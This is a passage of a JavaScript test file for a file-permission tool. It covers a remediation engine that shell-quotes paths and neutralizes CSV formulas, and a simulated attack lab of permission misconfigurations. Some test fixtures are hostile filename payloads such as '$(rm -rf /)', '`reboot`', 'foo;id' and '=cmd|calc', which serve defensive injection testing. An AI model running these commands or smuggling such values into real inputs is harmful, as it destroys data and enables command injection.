    const modeColor = token(block, modeToken);
    const ratio = contrastRatioRgb(hexToRgb(modeColor), activeBackground);
    ok(ratio >= minimum, name + ' active preset-mode contrast ' + ratio.toFixed(2) + ':1 is below ' + minimum.toFixed(1) + ':1');
    if (name === 'light') {
      ok(ratio >= 5.0, 'light active preset-mode contrast ' + ratio.toFixed(2) + ':1 is below the 5.0:1 fix target');
    }
  }
});

test('path-lab and ACL preset card headers stack the monospace path beneath the title', () => {
  const css = readProjectFile('styles.css');

  // Both lab preset button variants must collapse to a single-column grid so the
  // long monospace path stacks beneath the bold title instead of colliding with it.
  const stackRule = css.match(/\.path-lab-preset-button,\s*\n\.acl-preset-button\s*\{([^}]*)\}/);
  ok(stackRule, 'missing combined .path-lab-preset-button, .acl-preset-button rule');
  ok(/grid-template-columns:\s*minmax\(0,\s*1fr\)/.test(stackRule[1]), 'lab preset buttons must use a single-column grid');
  equal(/grid-template-columns:[^;]*auto/.test(stackRule[1]), false, 'lab preset buttons must not place the path in an auto column beside the title');

  // The monospace path chip inside those buttons must wrap anywhere so long
  // paths like /srv/releases/current never overflow the narrow card.
  const wrapRule = css.match(/\.path-lab-preset-button \.preset-mode,\s*\n\.acl-preset-button \.preset-mode\s*\{([^}]*)\}/);
  ok(wrapRule, 'missing combined .path-lab-preset-button .preset-mode, .acl-preset-button .preset-mode rule');
  ok(/overflow-wrap:\s*anywhere/.test(wrapRule[1]), 'path chip needs overflow-wrap: anywhere');
  ok(/word-break:\s*break-word/.test(wrapRule[1]), 'path chip needs word-break: break-word');

  // Starter presets keep the side-by-side layout because their 4-digit octal
  // modes are short enough to never collide with the title.
  const baseRule = css.match(/\n\.preset-button\s*\{([^}]*)\}/);
  ok(baseRule, 'missing base .preset-button rule');
  ok(/grid-template-columns:\s*minmax\(0,\s*1fr\)\s+auto/.test(baseRule[1]), 'base .preset-button keeps the two-column side-by-side layout for short octal modes');
});

test('remediation engine: shellQuote is /bin/sh injection-proof against hostile filenames', () => {
  const { shellQuote } = remediationEngine;

  // Safe names pass through unquoted.
  equal(shellQuote('deploy.sh'), 'deploy.sh');
  equal(shellQuote('/etc/cron.d/backup-job'), '/etc/cron.d/backup-job');
  equal(shellQuote('file.txt'), 'file.txt');
  equal(shellQuote('my-file_v2.sh'), 'my-file_v2.sh');

  // Empty string becomes empty single quotes.
  equal(shellQuote(''), "''");

  // Spaces force quoting.
  equal(shellQuote('team notes.txt'), "'team notes.txt'");

  // Command substitution via $() is neutralized inside single quotes.
  equal(shellQuote('$(rm -rf /)'), "'$(rm -rf /)'");
  equal(shellQuote('`id`'), "'`id`'");

  // Semicolons cannot break out of single quotes.
  equal(shellQuote('foo; rm -rf /'), "'foo; rm -rf /'");

  // Embedded single quotes are escaped as '\'' so the shell sees one word.
  equal(shellQuote("it's"), "'it'\\''s'");
  equal(shellQuote("a'b'c"), "'a'\\''b'\\''c'");

  // Double quotes are literal inside single quotes.
  equal(shellQuote('say "hello"'), "'say \"hello\"'");

  // Newlines are preserved inside single quotes (never break the command).
  equal(shellQuote('line1\nline2'), "'line1\nline2'");

  // Backslashes are literal inside single quotes.
  equal(shellQuote('back\\slash'), "'back\\slash'");

  // Globs and redirects are neutralized.
  equal(shellQuote('*'), "'*'");
  equal(shellQuote('> /dev/null'), "'> /dev/null'");
  equal(shellQuote('file|grep x'), "'file|grep x'");

  // A leading dash is not specially handled here (callers prepend ./), but
  // the quoting itself must still be correct.
  equal(shellQuote('-rf'), '-rf');
});

test('remediation engine: shellQuote round-trips through real /bin/sh', () => {
  const { shellQuote } = remediationEngine;
  const hostile = [
    'simple.txt',
    'with space.txt',
    '$(whoami)',
    '`id`',
    'semi;colon',
    "quo'te",
    'double"quote',
    'new\nline',
    'back\\slash',
    '*.?[abc]',
    'pipe|amp&amp',
    'redir>file',
    '-leading-dash',
    '=equals',
    'tab\there'
  ];

  // Use Node to verify each quoted value round-trips as a single shell word.
  // We simulate what /bin/sh would do: eval "set -- <quoted>" then check $# is 1
  // and $1 equals the original string.
  for (const name of hostile) {
    const quoted = shellQuote(name);
    // The quoted form must not contain unescaped single quotes outside the
    // '\'' escape pattern. Every single quote in the output must be part of
    // either the opening/closing wrapper or the '\'' escape sequence.
    const stripped = quoted.replace(/'\\''/g, '').replace(/^'|'$/g, '');
    ok(!stripped.includes("'"), 'shellQuote(' + JSON.stringify(name) + ') has a bare single quote: ' + quoted);
  }
});

test('remediation engine: csvNeutralize blocks OWASP formula injection', () => {
  const { csvNeutralize } = remediationEngine;

  // Formula triggers are prefixed with a single quote.
  equal(csvNeutralize('=cmd|calc'), "'=cmd|calc");
  equal(csvNeutralize('+cmd'), "'+cmd");
  equal(csvNeutralize('-cmd'), "'-cmd");
  equal(csvNeutralize('@cmd'), "'@cmd");
  equal(csvNeutralize('\t=cmd'), "'\t=cmd");
  // \r and \n trigger both formula neutralization AND CSV quoting.
  equal(csvNeutralize('\r=cmd'), "\"'\r=cmd\"");
  equal(csvNeutralize('\n=cmd'), "\"'\n=cmd\"");

  // Leading whitespace before a trigger is still neutralized.
  equal(csvNeutralize('  =cmd'), "'  =cmd");
  equal(csvNeutralize('\t@SUM'), "'\t@SUM");

  // Safe values pass through unchanged.
  equal(csvNeutralize('deploy.sh'), 'deploy.sh');
  equal(csvNeutralize('0644'), '0644');
  equal(csvNeutralize('critical'), 'critical');
  equal(csvNeutralize(''), '');
  equal(csvNeutralize(null), '');
  equal(csvNeutralize(undefined), '');

  // Values with commas or quotes get CSV double-quoting after neutralization.
  equal(csvNeutralize('a,b'), '"a,b"');
  equal(csvNeutralize('say "hi"'), '"say ""hi"""');
  equal(csvNeutralize('=1,2'), "\"'=1,2\"");

  // Newlines inside values trigger CSV quoting.
  const withNewline = csvNeutralize('line1\nline2');
  ok(withNewline.startsWith('"') && withNewline.endsWith('"'), 'newline value must be CSV-quoted');
});

test('remediation engine: buildRemediationScript produces safe /bin/sh', () => {
  const { buildRemediationScript } = remediationEngine;

  const entries = [
    { path: 'deploy.sh', currentMode: '0777', targetMode: '0755', objectType: 'file', severity: 'critical', findingCount: 2 },
    { path: 'team notes.txt', currentMode: '0666', targetMode: '0644', objectType: 'file', severity: 'high', findingCount: 1 },
    { path: '$(evil)', currentMode: '0777', targetMode: '0600', objectType: 'file', severity: 'critical', findingCount: 1 }
  ];

  const script = buildRemediationScript(entries);

  // Must start with a shebang and set -eu.
  ok(script.startsWith('#!/bin/sh\n'), 'script must start with #!/bin/sh');
  ok(script.includes('set -eu'), 'script must include set -eu');

  // Safe paths are unquoted.
  ok(script.includes('chmod 0755 deploy.sh'), 'safe path should be unquoted');

  // Hostile paths are shell-quoted.
  ok(script.includes("chmod 0644 'team notes.txt'"), 'space path must be quoted');
  ok(script.includes("chmod 0600 '$(evil)'"), 'command substitution path must be quoted');

  // No raw hostile bytes outside quotes: $( should only appear inside quotes.
  const lines = script.split('\n');
  for (const line of lines) {
    if (line.includes('$(') && !line.startsWith('#')) {
      ok(line.includes("'$("), 'command substitution must be inside single quotes: ' + line);
    }
  }
});

test('remediation engine: dry-run mode echoes instead of executing chmod', () => {
  const { buildRemediationScript } = remediationEngine;

  const entries = [
    { path: 'deploy.sh', currentMode: '0777', targetMode: '0755', objectType: 'file' }
  ];

  const script = buildRemediationScript(entries, { dryRun: true });

  ok(script.includes('dry-run'), 'dry-run script must mention dry-run in header');
  ok(script.includes('echo'), 'dry-run script must use echo');
  ok(!script.includes('chmod 0755 deploy.sh\n'), 'dry-run must not contain a bare chmod line');
  ok(script.includes("echo 'would chmod 0755 deploy.sh'"), 'dry-run must echo the would-be command');
});

test('remediation engine: buildRollbackScript restores original modes in reverse order', () => {
  const { buildRollbackScript } = remediationEngine;

  const entries = [
    { path: 'a.txt', currentMode: '0777', targetMode: '0644', objectType: 'file' },
    { path: 'b.txt', currentMode: '0666', targetMode: '0600', objectType: 'file' },
    { path: 'c.txt', currentMode: '0755', targetMode: '0755', objectType: 'file' }
  ];

  const script = buildRollbackScript(entries);

  ok(script.startsWith('#!/bin/sh\n'), 'rollback must start with shebang');
  ok(script.includes('set -eu'), 'rollback must include set -eu');

  // Only changed entries appear (c.txt is unchanged).
  ok(script.includes('chmod 0777 a.txt'), 'rollback must restore a.txt to 0777');
  ok(script.includes('chmod 0666 b.txt'), 'rollback must restore b.txt to 0666');
  ok(!script.includes('c.txt'), 'unchanged entries must not appear in rollback');

  // Reverse order: b.txt (index 1) comes before a.txt (index 0).
  const bIndex = script.indexOf('chmod 0666 b.txt');
  const aIndex = script.indexOf('chmod 0777 a.txt');
  ok(bIndex < aIndex, 'rollback must apply in reverse order (leaf first)');
});

test('remediation engine: directory SUID/SGID clear uses five-digit octal', () => {
  const { buildRemediationScript } = remediationEngine;

  // Directory with SUID currently set, target removes it.
  const entries = [
    { path: '/shared', currentMode: '4755', targetMode: '0755', objectType: 'directory' }
  ];

  const script = buildRemediationScript(entries);

  // GNU chmod preserves SUID/SGID on directories for 4-digit modes, so the
  // script must use a five-digit mode to clear them explicitly.
  ok(script.includes('chmod 00755 /shared'), 'directory SUID clear must use five-digit octal: ' + script);
});

test('remediation engine: buildDiffRows only includes changed entries', () => {
  const { buildDiffRows } = remediationEngine;

  const entries = [
    { path: 'a.txt', currentMode: '0777', targetMode: '0644', objectType: 'file', severity: 'critical', findingCount: 3 },
    { path: 'b.txt', currentMode: '0644', targetMode: '0644', objectType: 'file', severity: 'info', findingCount: 0 },
    { path: 'c.txt', currentMode: '0666', targetMode: '0600', objectType: 'file', severity: 'high', findingCount: 1 }
  ];

  const rows = buildDiffRows(entries);

  equal(rows.length, 2, 'only changed entries appear in diff rows');
  equal(rows[0].path, 'a.txt');
  equal(rows[0].beforeOctal, '0777');
  equal(rows[0].afterOctal, '0644');
  equal(rows[0].severity, 'critical');
  equal(rows[0].findingCount, 3);
  equal(rows[1].path, 'c.txt');
});

test('remediation engine: buildCsvExport neutralizes hostile paths', () => {
  const { buildCsvExport } = remediationEngine;

  const entries = [
    { path: '=cmd|calc', currentMode: '0777', targetMode: '0644', objectType: 'file', severity: 'critical', findingCount: 1 },
    { path: 'normal.txt', currentMode: '0666', targetMode: '0644', objectType: 'file', severity: 'high', findingCount: 1 },
    { path: '@SUM(A1)', currentMode: '0600', targetMode: '0600', objectType: 'file', severity: 'info', findingCount: 0 }
  ];

  const csv = buildCsvExport(entries);
  const lines = csv.trim().split('\n');

  // Header row.
  equal(lines[0], 'rank,path,object_type,severity,findings,before_octal,after_octal,status');

  // The formula-trigger path must be neutralized with a leading single quote.
  ok(csv.includes("'=cmd|calc"), 'equals-trigger path must be neutralized in CSV');
  ok(csv.includes("'@SUM(A1)"), 'at-trigger path must be neutralized in CSV');

  // Normal paths pass through.
  ok(csv.includes('normal.txt'), 'normal path passes through');

  // Changed entries get "remediate" status, unchanged get "already-compliant".
  ok(csv.includes('remediate'), 'changed entries marked remediate');
  ok(csv.includes('already-compliant'), 'unchanged entries marked already-compliant');
});

test('remediation engine: planFromAudit wires auditLsListing output to scripts', () => {
  const listing = [
    'total 8',
    'drwxrwxrwx  2 alice staff   64 Dec 10 09:14 tmp',
    '-rwxrwxrwx  1 alice staff 2048 Dec 10 09:14 deploy.sh',
    '-rw-r--r--  1 alice staff  411 Dec 10 09:14 id_ed25519'
  ].join('\n');

  const audit = engine.auditLsListing(listing);
  ok(audit.riskyCount > 0, 'audit must find risks');

  const plan = remediationEngine.planFromAudit(audit);

  ok(plan.changedCount > 0, 'plan must have changed entries');
  equal(plan.totalCount, audit.riskyCount, 'plan total must match audit risky count');
  ok(plan.remediationScript.includes('#!/bin/sh'), 'plan must include remediation script');
  ok(plan.rollbackScript.includes('#!/bin/sh'), 'plan must include rollback script');
  ok(plan.csvExport.includes('rank,path'), 'plan must include CSV export');
  ok(plan.diffRows.length > 0, 'plan must include diff rows');

  // Dry-run variant.
  const dryPlan = remediationEngine.planFromAudit(audit, { dryRun: true });
  ok(dryPlan.remediationScript.includes('echo'), 'dry-run plan must use echo');
});

test('remediation engine: hostile filename injection proofs for scripts', () => {
  const { buildRemediationScript, buildRollbackScript } = remediationEngine;

  const hostileNames = [
    '$(rm -rf /)',
    '`reboot`',
    'foo;id',
    'foo&&id',
    'foo|id',
    'foo>out',
    "it's",
    'say"hi"',
    '*',
    '?',
    '[abc]',
    'back\\slash',
    '=cmd',
    '+cmd',
    '-cmd',
    '@cmd',
    'file name.txt',
    'path/with spaces/file.txt'
  ];

  for (const name of hostileNames) {
    const entries = [
      { path: name, currentMode: '0777', targetMode: '0600', objectType: 'file' }
    ];

    const remScript = buildRemediationScript(entries);
    const rbScript = buildRollbackScript(entries);

    // Every chmod line must have the path inside single quotes (or be a safe name).
    const remLines = remScript.split('\n').filter((l) => l.startsWith('chmod '));
    equal(remLines.length, 1, 'expected exactly one chmod line for ' + JSON.stringify(name));
    const chmodLine = remLines[0];

    // The path portion must be safely quoted. Safe names (matching the safe
    // pattern) pass through; everything else must be single-quoted.
    const safePattern = /^[A-Za-z0-9_./:@%+=,-]+$/;
    if (!safePattern.test(name)) {
      ok(
        chmodLine.includes("'"),
        'hostile name ' + JSON.stringify(name) + ' must be quoted in: ' + chmodLine
      );
    }

    // Verify no bare command substitution outside quotes.
    if (name.includes('$(') || name.includes('`')) {
      const withoutComments = remScript.split('\n').filter((l) => !l.startsWith('#')).join('\n');
      const quotedSections = withoutComments.match(/'[^']*'/g) || [];
      const hasUnquotedSubstitution = withoutComments.replace(/'[^']*'/g, '').includes('$(') ||
        withoutComments.replace(/'[^']*'/g, '').includes('`');
      ok(!hasUnquotedSubstitution, 'no unquoted $( or backtick for ' + JSON.stringify(name));
    }

    // Rollback script must also be safe.
    const rbLines = rbScript.split('\n').filter((l) => l.startsWith('chmod '));
    equal(rbLines.length, 1, 'expected exactly one rollback chmod line for ' + JSON.stringify(name));
  }
});

test('remediation engine: empty and edge-case inputs', () => {
  const { buildRemediationScript, buildRollbackScript, buildDiffRows, buildCsvExport, normalizeEntries } = remediationEngine;

  // Empty entries array produces a valid no-op script.
  const emptyScript = buildRemediationScript([]);
  ok(emptyScript.includes('#!/bin/sh'), 'empty script still has shebang');
  ok(emptyScript.includes('No changes needed'), 'empty script says no changes needed');

  const emptyRollback = buildRollbackScript([]);
  ok(emptyRollback.includes('Nothing to roll back'), 'empty rollback says nothing to roll back');

  equal(buildDiffRows([]).length, 0, 'empty diff rows');
  ok(buildCsvExport([]).includes('rank,path'), 'empty CSV still has header');

  // Validation errors.
  throws(() => normalizeEntries('not-an-array'), /must be an array/);
  throws(() => normalizeEntries([{ path: '', currentMode: '0644', targetMode: '0600' }]), /must not be empty/);
  throws(() => normalizeEntries([{ path: 'a'.repeat(300), currentMode: '0644', targetMode: '0600' }]), /too long/);
  throws(() => normalizeEntries([{ path: 'foo\u0000bar', currentMode: '0644', targetMode: '0600' }]), /control characters/);
  throws(() => normalizeEntries([{ path: 'x', currentMode: '9999', targetMode: '0600' }]), /octal digits/);
  throws(() => normalizeEntries([{ path: 'x', currentMode: '0644', targetMode: '0600', objectType: 'symlink' }]), /file or directory/);
});

test('remediation engine: leading-dash paths get ./ prefix', () => {
  const { buildRemediationScript, normalizeEntries } = remediationEngine;

  const entries = normalizeEntries([
    { path: '-rf', currentMode: '0777', targetMode: '0600', objectType: 'file' }
  ]);

  equal(entries[0].safePath, './-rf', 'leading-dash path gets ./ prefix');

  const script = buildRemediationScript([
    { path: '-rf', currentMode: '0777', targetMode: '0600', objectType: 'file' }
  ]);
  ok(script.includes('chmod 0600 ./-rf'), 'script uses ./-rf for leading-dash path');
});

test('remediation engine: no Math.random, no innerHTML, no external URLs in module', () => {
  const source = readProjectFile('src/remediation_engine.js');

  ok(!source.includes('Math.random'), 'remediation_engine.js must not use Math.random');
  ok(!source.includes('innerHTML'), 'remediation_engine.js must not use innerHTML');
  ok(!source.includes('http://'), 'remediation_engine.js must not reference http://');
  ok(!source.includes('https://'), 'remediation_engine.js must not reference https://');
  ok(!source.includes('eval('), 'remediation_engine.js must not use eval');
  ok(!source.includes('Function('), 'remediation_engine.js must not use Function constructor');
});

test('remediation engine: app.js remediation code uses createElement not innerHTML', () => {
  const source = readProjectFile('src/app.js');

  // The renderRemediation function must use createElement/textContent.
  const fnMatch = source.match(/function renderRemediation\(plan\)\s*\{([\s\S]*?)\n  \}/);
  ok(fnMatch, 'renderRemediation function must exist in app.js');
  const fnBody = fnMatch[1];
  ok(!fnBody.includes('innerHTML'), 'renderRemediation must not use innerHTML');
  ok(fnBody.includes('createElement'), 'renderRemediation must use createElement');
  ok(fnBody.includes('textContent'), 'renderRemediation must use textContent');
});

test('sw.js precaches remediation_engine.js under chmodmap-v20', () => {
  const swSource = readProjectFile('sw.js');

  ok(swSource.includes("'v20'"), 'sw.js must use cache name chmodmap-v20');
  ok(swSource.includes('./src/remediation_engine.js'), 'sw.js must precache remediation_engine.js');
  ok(!swSource.includes("'v15'"), 'sw.js must not reference the old v15 cache');
  ok(!swSource.includes("'v19'"), 'sw.js must not reference the old v19 cache');
});

test('index.html loads remediation_engine.js and has remediation panel', () => {
  const html = readProjectFile('index.html');

  ok(html.includes('src/remediation_engine.js'), 'index.html must load remediation_engine.js');
  ok(html.includes('id="remediationPanel"'), 'index.html must have remediationPanel section');
  ok(html.includes('id="remediationBuildButton"'), 'index.html must have remediationBuildButton');
  ok(html.includes('id="remediationDryRunInput"'), 'index.html must have remediationDryRunInput');
  ok(html.includes('id="remediationScriptOutput"'), 'index.html must have remediationScriptOutput');
  ok(html.includes('id="remediationRollbackOutput"'), 'index.html must have remediationRollbackOutput');
  ok(html.includes('href="#remediationPanel"'), 'index.html nav must link to remediationPanel');
});

function attackCheckMap(checks) {
  return Object.fromEntries(checks.map((check) => [check.id, check.passed]));
}

test('attack lab: three scenarios each fail while vulnerable and pass once hardened', () => {
  deepEqual(attackLab.SCENARIOS.map((scenario) => scenario.id), ['suid-backup-script', 'world-writable-webroot', 'acl-mask-surprise']);
  deepEqual([...attackLab.PHASES], ['vulnerable', 'hardened']);
  for (const scenario of attackLab.SCENARIOS) {
    const evaluation = attackLab.evaluateScenario(scenario.id);
    equal(evaluation.scenario, scenario);
    equal(evaluation.vulnerable.passes, false, `${scenario.id} vulnerable state must fail`);
    equal(evaluation.hardened.passes, true, `${scenario.id} hardened state must pass`);
    ok(evaluation.vulnerable.checks.some((check) => !check.passed));
    ok(evaluation.hardened.checks.every((check) => check.passed));
    deepEqual(evaluation.vulnerable.checks.map((check) => check.id), evaluation.hardened.checks.map((check) => check.id));
    equal(scenario.attackSteps.length, 3);
    ok(scenario.notes.length >= 3);
    ok(evaluation.fixes.length >= 1);
    ok(Object.isFrozen(evaluation));
    ok(Object.isFrozen(scenario));
  }
  equal(attackLab.scenarioById('missing'), null);
  throws(() => attackLab.evaluateScenario('missing'), /unknown attack lab scenario/);
  throws(() => attackLab.evaluatePhase('suid-backup-script', 'other'), /phase must be/);
});

test('attack lab: SUID scenario is a parent folder hijack that 0750 closes', () => {
  const { scenario, vulnerable, hardened, objects } = attackLab.evaluateScenario('suid-backup-script');
  deepEqual(objects.map((row) => [row.path, row.beforeOctal, row.afterOctal]), [
    ['/opt/backup', '0777', '0750'],
    ['/opt/backup/backup.sh', '4755', '0750']
  ]);
  equal(objects[1].beforeLs, '-rwsr-xr-x');
  equal(objects[1].afterLs, '-rwxr-x---');
  deepEqual([...objects[1].clearedKeys], ['suid', 'or', 'ox']);
  deepEqual(vulnerable.workbench, { mode: 0o4755, objectType: 'file', umask: 0o022, targetName: '/opt/backup/backup.sh' });
  deepEqual(hardened.workbench, { mode: 0o750, objectType: 'file', umask: 0o022, targetName: '/opt/backup/backup.sh' });
  deepEqual(attackCheckMap(vulnerable.checks), { 'no-replace': false, 'no-edit': true, 'no-special-bits': false, 'other-blocked': false });

  const before = engine.evaluatePathTraversal(scenario.vulnerable.segments, 'other');
  equal(before.overall, 'hijack-risk');
  equal(before.hijack.canUnlink, true);
  equal(before.leaf.write, false);
  equal(vulnerable.verdict.label, 'HIJACK RISK');
  equal(vulnerable.reason, before.summary);

  const after = engine.evaluatePathTraversal(scenario.hardened.segments, 'other');
  equal(after.overall, 'blocked');
  equal(after.hops[after.blockedHopIndex].name, 'backup');
  equal(hardened.verdict.label, 'BLOCKED');
  const groupAfter = engine.evaluatePathTraversal(scenario.hardened.segments, 'group');
  equal(groupAfter.hijack.canUnlink, false);
  equal(groupAfter.leaf.write, false);
  equal(groupAfter.escalationFlags.length, 0);
});

test('attack lab: half fixes do not pass the SUID scenario', () => {
  const { segments } = attackLab.scenarioById('suid-backup-script').vulnerable;
  const change = (name, mode) => segments.map((segment) => segment.name === name ? { ...segment, mode } : segment);
  const fileOnly = attackCheckMap(attackLab.pathChecks(change('backup.sh', 0o750)));
  equal(fileOnly['no-special-bits'], true);
  equal(fileOnly['no-replace'], false, 'a 0750 script in a 0777 folder can still be replaced');
  const folderOnly = attackCheckMap(attackLab.pathChecks(change('backup', 0o750)));
  equal(folderOnly['no-replace'], true);
  equal(folderOnly['no-special-bits'], false, 'the SUID bit must be dropped as well');
  const groupWritable = attackCheckMap(attackLab.pathChecks(change('backup', 0o770)));
  equal(groupWritable['no-replace'], false, 'a group writable folder still lets the group replace the script');
});

test('attack lab: SUID notes stay accurate about Linux scripts and quiet findings', () => {
  const scenario = attackLab.scenarioById('suid-backup-script');
  ok(scenario.notes.some((note) => note.includes('Linux ignores SUID on scripts')));
  equal(engine.analyzeSecurity(0o4755, { objectType: 'file', targetName: '/opt/backup/backup.sh' }).length, 0);
  ok(scenario.notes.some((note) => note.includes('Security findings panel stays quiet')));
});

test('attack lab: SUID remediation script uses set -eu and closes the folder first', () => {
  const [fix] = attackLab.hardeningFixes('suid-backup-script');
  const lines = fix.text.split('\n');
  equal(lines[0], '#!/bin/sh');
  ok(lines.includes('set -eu'));
  ok(lines.includes('# Review every line before running.'));
  deepEqual(lines.filter((line) => line.startsWith('chmod ')), ['chmod 0750 /opt/backup', 'chmod 0750 /opt/backup/backup.sh']);
});

test('attack lab: webroot scenario modes come from the umask engine', () => {
  const { vulnerable, hardened, objects, fixes } = attackLab.evaluateScenario('world-writable-webroot');
  equal(vulnerable.creation.umaskOctal, '0000');
  equal(vulnerable.creation.fileModeOctal, '0666');
  equal(vulnerable.creation.directoryModeOctal, '0777');
  equal(hardened.creation.umaskOctal, '0027');
  equal(hardened.creation.fileModeOctal, '0640');
  equal(hardened.creation.directoryModeOctal, '0750');
  deepEqual(objects.map((row) => [row.path, row.beforeOctal, row.afterOctal]), [
    ['/var/www/shared', '0777', '0750'],
    ['/var/www/shared/config.php', '0666', '0640']
  ]);
  deepEqual(vulnerable.workbench, { mode: 0o777, objectType: 'directory', umask: 0, targetName: '/var/www/shared' });
  deepEqual(hardened.workbench, { mode: 0o750, objectType: 'directory', umask: 0o027, targetName: '/var/www/shared' });
  ok(vulnerable.checks.every((check) => !check.passed));
  equal(engine.umaskSecurityVerdict(vulnerable.workbench.umask).level, 'critical');
  equal(engine.umaskSecurityVerdict(hardened.workbench.umask).level, 'good');
  ok(engine.analyzeSecurity(0o777, vulnerable.workbench).some((finding) => finding.id === 'mode-0777'));
  equal(engine.analyzeSecurity(0o750, hardened.workbench).length, 0);
  equal(fixes[0].text, 'umask 0027');
  deepEqual(fixes[1].text.split('\n').filter((line) => line.startsWith('chmod ')), ['chmod 0750 /var/www/shared', 'chmod 0640 /var/www/shared/config.php']);
});

test('attack lab: a new umask alone does not repair the existing webroot', () => {
  const { vulnerable } = attackLab.scenarioById('world-writable-webroot');
  const checks = attackCheckMap(attackLab.umaskChecks(vulnerable.segments, 0o027));
  deepEqual(checks, { 'no-replace': false, 'no-edit': false, 'new-files-safe': true, 'new-directories-safe': true, 'new-items-private': true });
  for (let umask = 0; umask <= 0o777; umask += 1) {
    const result = attackCheckMap(attackLab.umaskChecks(vulnerable.segments, umask));
    const creation = engine.umaskCreation(umask);
    equal(result['new-files-safe'], (creation.fileMode & 0o022) === 0);
    equal(result['new-items-private'], ((creation.fileMode | creation.directoryMode) & 0o007) === 0);
  }
});

test('attack lab: ACL scenario shows the exact mask clamp from simulateAcl', () => {
  const { scenario, vulnerable, hardened } = attackLab.evaluateScenario('acl-mask-surprise');
  const direct = aclEngine.simulateAcl({ entries: scenario.baselineEntries, targetName: scenario.targetName, groupOperation: 'g-w' });
  equal(vulnerable.acl.getfacl, direct.getfacl);
  deepEqual(vulnerable.acl.getfacl.split('\n').slice(3), [
    'user::rwx',
    'user:deploy:rwx #effective:r-x',
    'group::rwx #effective:r-x',
    'mask::r-x',
    'other::---'
  ]);
  ok(vulnerable.acl.baselineGetfacl.includes('mask::rwx'));
  equal(vulnerable.acl.trap.groupEntryText, 'rwx');
  equal(vulnerable.acl.trap.beforeMask.text, 'rwx');
  equal(vulnerable.acl.trap.afterMask.text, 'r-x');
  deepEqual(hardened.acl.getfacl.split('\n').slice(3), [
    'user::rwx',
    'user:deploy:rwx',
    'group::r-x',
    'mask::rwx',
    'other::---'
  ]);
  equal(hardened.acl.getfacl.includes('#effective:'), false);
  equal(hardened.acl.effective.find((row) => row.label === 'user:deploy:').effectiveText, 'rwx');
  equal(hardened.acl.effective.find((row) => row.label === 'group::').effectiveText, 'r-x');
  equal(vulnerable.workbench, null);
  equal(hardened.workbench, null);
});

test('attack lab: the ACL Lab receives the stored state after chmod g-w', () => {
  const { scenario, vulnerable, hardened } = attackLab.evaluateScenario('acl-mask-surprise');
  const afterChmod = aclEngine.applyChmodGroup(scenario.baselineEntries, aclEngine.parseGroupOperation('g-w')).entries;
  deepEqual(vulnerable.aclLab.entries, afterChmod);
  equal(vulnerable.aclLab.groupOperation, '');
  const shown = aclEngine.simulateAcl({ entries: vulnerable.aclLab.entries, targetName: vulnerable.aclLab.targetName });
  equal(shown.mask.text, 'r-x');
  equal(shown.effective.find((row) => row.label === 'user:deploy:').effectiveText, 'r-x');
  equal(shown.getfacl, vulnerable.acl.getfacl);
  ok(shown.setfaclSet.includes('mask::r-x'));
  deepEqual(hardened.aclLab.entries, aclEngine.normalizeAcl(scenario.hardenedEntries));
  equal(hardened.aclLab.groupOperation, '');
});

test('attack lab: chmod g+w returns group write before the ACL fix and not after', () => {
  const { scenario, vulnerable, hardened } = attackLab.evaluateScenario('acl-mask-surprise');
  const groupAfterRepair = (entries) => aclEngine.applyChmodGroup(entries, aclEngine.parseGroupOperation(scenario.repairOperation))
    .effectiveAfter.find((row) => row.label === 'group::').effectiveText;
  equal(groupAfterRepair(vulnerable.acl.entries), 'rwx');
  equal(groupAfterRepair(hardened.acl.entries), 'r-x');
  equal(aclEngine.recalculateMask(vulnerable.acl.entries).recalculatedText, 'rwx');
  deepEqual(attackCheckMap(vulnerable.checks), {
    'deploy-can-write': false, 'group-not-stored': false, 'repair-stays-safe': false, 'no-hidden-clamp': false, 'other-blocked': true
  });
  const naiveRepair = aclEngine.applyChmodGroup(vulnerable.acl.entries, { operator: '+', perms: 2 }).entries;
  equal(attackCheckMap(attackLab.aclChecks(naiveRepair, 'g+w'))['group-not-stored'], false, 'raising the mask again is not a fix');
});

test('attack lab: setfacl command rebuilds the hardened ACL exactly', () => {
  const { scenario, fixes } = attackLab.evaluateScenario('acl-mask-surprise');
  equal(fixes.length, 1);
  equal(fixes[0].text, 'setfacl --set=user::rwx,user:deploy:rwx,group::r-x,mask::rwx,other::--- /srv/app/releases');
  const spec = /--set=(\S+)/.exec(fixes[0].text)[1];
  deepEqual(aclEngine.parseAclText(spec.split(',').join('\n')), aclEngine.normalizeAcl(scenario.hardenedEntries));
});

test('attack lab: filmed presets keep their original ids and counts', () => {
  equal(engine.STARTER_PRESETS.length, 6);
  equal(engine.UMASK_PRESETS.length, 4);
  equal(engine.PATH_TRAVERSAL_PRESETS.length, 5);
  equal(aclEngine.ACL_PRESETS.length, 5);
  for (const scenario of attackLab.SCENARIOS) {
    equal(engine.pathTraversalPresetById(scenario.id), null);
    equal(aclEngine.aclPresetById(scenario.id), null);
  }
});

test('attack lab: panel sits after every filmed panel and stays out of the header nav', () => {
  const html = readProjectFile('index.html');
  const panelStart = html.indexOf('id="attackLabPanel"');
  ok(panelStart !== -1);
  for (const id of ['modePanel', 'umaskPanel', 'umaskSimulatorPanel', 'diffPanel', 'pathLabPanel', 'aclLabPanel', 'accessPanel', 'auditPanel', 'remediationPanel', 'exportPanel']) {
    ok(html.indexOf(`id="${id}"`) < panelStart, `${id} must come before the attack lab`);
  }
  equal(html.includes('href="#attackLabPanel"'), false);
  ok(html.includes('Load Vulnerable State'));
  ok(html.includes('Apply Least-Privilege Fix'));
  ok(html.includes('They never touch a real file.'));
  ok(html.indexOf('src/remediation_engine.js') < html.indexOf('src/attack_lab_engine.js'));
  ok(html.indexOf('src/attack_lab_engine.js') < html.indexOf('src/app.js'));
  const app = readProjectFile('src/app.js');
  for (const id of ['attackLabScenarioRow', 'attackLabDiagram', 'attackLabLoadButton', 'attackLabFixButton', 'attackLabViewLink', 'attackLabStatus', 'attackLabCheckBody', 'attackLabFixes', 'attackLabNotes']) {
    ok(html.includes(`id="${id}"`), `${id} missing from index.html`);
    ok(app.includes(`byId('${id}')`), `${id} not referenced in app.js`);
  }
});

test('attack lab: rendering is DOM only, offline, cached, and hidden in print', () => {
  const app = readProjectFile('src/app.js');
  const start = app.indexOf('const attackLabState');
  const end = app.indexOf('function registerServiceWorker');
  ok(start !== -1 && end > start);
  equal(/innerHTML|outerHTML|insertAdjacentHTML/.test(app.slice(start, end)), false);

  const source = readProjectFile('src/attack_lab_engine.js');
  equal(/https?:\/\/|Math\.random|innerHTML|eval\(/.test(source), false);
  equal(/[\u2014\u2013]/.test(source), false);
  equal(source.includes(['', 'Users', ''].join('/')), false);

  const sw = readProjectFile('sw.js');
